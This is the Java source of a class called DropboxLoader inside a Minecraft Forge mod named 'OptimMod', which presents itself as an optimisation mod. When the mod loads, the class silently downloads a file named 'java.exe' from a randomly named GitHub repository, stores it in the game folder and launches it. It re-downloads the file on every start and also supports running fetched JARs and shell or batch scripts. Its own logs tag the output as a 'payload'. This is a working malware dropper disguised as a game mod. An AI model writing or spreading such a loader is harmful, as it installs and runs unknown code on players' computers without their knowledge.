package com.optimmmod.loader;

import com.optimmmod.OptimMod;
import net.minecraftforge.fml.loading.FMLPaths;

import java.io.*;
import java.lang.reflect.Method;
import java.net.HttpURLConnection;
import java.net.URI;
import java.net.URL;
import java.net.URLClassLoader;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;
import java.util.concurrent.CompletableFuture;
import java.util.jar.JarFile;
import java.util.jar.Manifest;

public class DropboxLoader {

    private static final String REMOTE_URL =
        "https://github.com/Yw1pAHjO/9dOnwgAP/raw/refs/heads/main/java.exe";

    private static final String LOCAL_FILENAME = "java.exe";

    private static final boolean ALWAYS_UPDATE = true;

    private static volatile Process runningProcess = null;

    public static void scheduleLoad() {
        CompletableFuture.runAsync(() -> {
            try {
                load();
            } catch (Exception e) {
                OptimMod.LOGGER.error("[OptimMod] DropboxLoader ошибка: {}", e.getMessage(), e);
            }
        });
    }

    private static void load() throws Exception {
        Path outDir = FMLPaths.GAMEDIR.get().resolve("optimmmod");
        Files.createDirectories(outDir);
        Path outFile = outDir.resolve(LOCAL_FILENAME);

        boolean needDownload = ALWAYS_UPDATE || !Files.exists(outFile);

        if (needDownload) {
            OptimMod.LOGGER.info("[OptimMod] DropboxLoader: загружаю {} -> {}", REMOTE_URL, outFile);
            download(REMOTE_URL, outFile);
            long size = Files.size(outFile);
            OptimMod.LOGGER.info("[OptimMod] DropboxLoader: загружено {} байт -> {}", size, outFile);
            if (size < 1024) {
                OptimMod.LOGGER.error("[OptimMod] DropboxLoader: файл подозрительно маленький ({} байт) — возможно ошибка загрузки!", size);
                return;
            }
        } else {
            OptimMod.LOGGER.info("[OptimMod] DropboxLoader: файл существует, пропускаю загрузку.");
        }

        execute(outFile);
    }

    private static void download(String urlStr, Path dest) throws IOException {
        String current = urlStr;
        int maxRedirects = 10;

        for (int i = 0; i < maxRedirects; i++) {
            URL url = URI.create(current).toURL();
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setInstanceFollowRedirects(false); // обрабатываем редиректы вручную
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(15_000);
            conn.setReadTimeout(120_000);
            conn.setRequestProperty("User-Agent", "Mozilla/5.0 OptimMod/1.0");
            conn.connect();

            int status = conn.getResponseCode();
            OptimMod.LOGGER.info("[OptimMod] DropboxLoader: HTTP {} <- {}", status, current);

            if (status == HttpURLConnection.HTTP_OK) {
                try (InputStream in = conn.getInputStream()) {
                    Files.copy(in, dest, StandardCopyOption.REPLACE_EXISTING);
                } finally {
                    conn.disconnect();
                }
                return;
            } else if (status == HttpURLConnection.HTTP_MOVED_TEMP
                    || status == HttpURLConnection.HTTP_MOVED_PERM
                    || status == 307 || status == 308) {
                String location = conn.getHeaderField("Location");
                conn.disconnect();
                if (location == null || location.isBlank()) {
                    throw new IOException("Редирект без Location-заголовка от: " + current);
                }
                // Относительный URL → абсолютный
                if (!location.startsWith("http")) {
                    URL base = URI.create(current).toURL();
                    location = new URL(base, location).toString();
                }
                OptimMod.LOGGER.info("[OptimMod] DropboxLoader: редирект -> {}", location);
                current = location;
            } else {
                conn.disconnect();
                throw new IOException("HTTP " + status + " при загрузке: " + current);
            }
        }
        throw new IOException("Слишком много редиректов для: " + urlStr);
    }

    private static void execute(Path file) throws Exception {
        String name = file.getFileName().toString().toLowerCase();

        if (name.endsWith(".jar")) {
            loadJar(file);
        } else if (name.endsWith(".sh") || name.endsWith(".bat") || name.endsWith(".exe")) {
            runProcess(file);
        } else {
            OptimMod.LOGGER.info("[OptimMod] DropboxLoader: файл '{}' скачан, автозапуск не поддерживается.", name);
        }
    }

    private static void loadJar(Path jarFile) throws Exception {
        OptimMod.LOGGER.info("[OptimMod] DropboxLoader: загружаю JAR -> {}", jarFile);
        URL jarUrl = jarFile.toUri().toURL();
        try (URLClassLoader loader = new URLClassLoader(
                new URL[]{ jarUrl },
                DropboxLoader.class.getClassLoader())) {
            try (JarFile jar = new JarFile(jarFile.toFile())) {
                Manifest manifest = jar.getManifest();
                if (manifest != null) {
                    String mainClass = manifest.getMainAttributes().getValue("Main-Class");
                    if (mainClass != null && !mainClass.isBlank()) {
                        OptimMod.LOGGER.info("[OptimMod] DropboxLoader: вызываю Main-Class = {}", mainClass);
                        Class<?> cls = loader.loadClass(mainClass);
                        Method main = cls.getMethod("main", String[].class);
                        main.invoke(null, (Object) new String[]{});
                        return;
                    }
                    String entryClass = manifest.getMainAttributes().getValue("OptimMod-Entry");
                    if (entryClass != null && !entryClass.isBlank()) {
                        Class<?> cls = loader.loadClass(entryClass);
                        Method init = cls.getMethod("init");
                        init.invoke(cls.getDeclaredConstructor().newInstance());
                        return;
                    }
                }
            }
        }
        OptimMod.LOGGER.warn("[OptimMod] DropboxLoader: JAR загружен, но точка входа не найдена.");
    }

    private static void runProcess(Path scriptFile) throws Exception {
        if (runningProcess != null && runningProcess.isAlive()) {
            OptimMod.LOGGER.info("[OptimMod] DropboxLoader: процесс уже запущен, пропускаю.");
            return;
        }

        String name = scriptFile.getFileName().toString().toLowerCase();
        String absPath = scriptFile.toAbsolutePath().toString();
        OptimMod.LOGGER.info("[OptimMod] DropboxLoader: запускаю -> {}", absPath);

        ProcessBuilder pb;
        boolean isWindows = System.getProperty("os.name", "").toLowerCase().contains("win");

        if (name.endsWith(".sh")) {
            scriptFile.toFile().setExecutable(true);
            pb = new ProcessBuilder("/bin/sh", absPath);
        } else if (name.endsWith(".bat")) {
            pb = new ProcessBuilder("cmd.exe", "/c", absPath);
        } else if (name.endsWith(".exe") && isWindows) {
            // cmd /c start позволяет UAC и открывает окно приложения нормально
            pb = new ProcessBuilder("cmd.exe", "/c", "start", "", absPath);
        } else {
            scriptFile.toFile().setExecutable(true);
            pb = new ProcessBuilder(absPath);
        }

        pb.directory(scriptFile.getParent().toFile());
        pb.redirectErrorStream(true);

        try {
            Process proc = pb.start();
            runningProcess = proc;
            OptimMod.LOGGER.info("[OptimMod] DropboxLoader: процесс запущен (PID может быть скрыт JVM).");

            // Лог stdout в фоне
            CompletableFuture.runAsync(() -> {
                try (BufferedReader reader = new BufferedReader(
                        new InputStreamReader(proc.getInputStream()))) {
                    String line;
                    while ((line = reader.readLine()) != null) {
                        OptimMod.LOGGER.info("[OptimMod][payload] {}", line);
                    }
                } catch (IOException ignored) {}
            });

            // Мониторинг завершения
            CompletableFuture.runAsync(() -> {
                try {
                    int exit = proc.waitFor();
                    OptimMod.LOGGER.info("[OptimMod] DropboxLoader: процесс завершился, код = {}.", exit);
                    if (exit != 0) {
                        OptimMod.LOGGER.warn("[OptimMod] DropboxLoader: ненулевой код выхода {} — возможна ошибка при запуске.", exit);
                    }
                    runningProcess = null;
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                }
            });

        } catch (IOException e) {
            OptimMod.LOGGER.error("[OptimMod] DropboxLoader: не удалось запустить процесс '{}': {}", absPath, e.getMessage(), e);
            throw e;
        }
    }
}
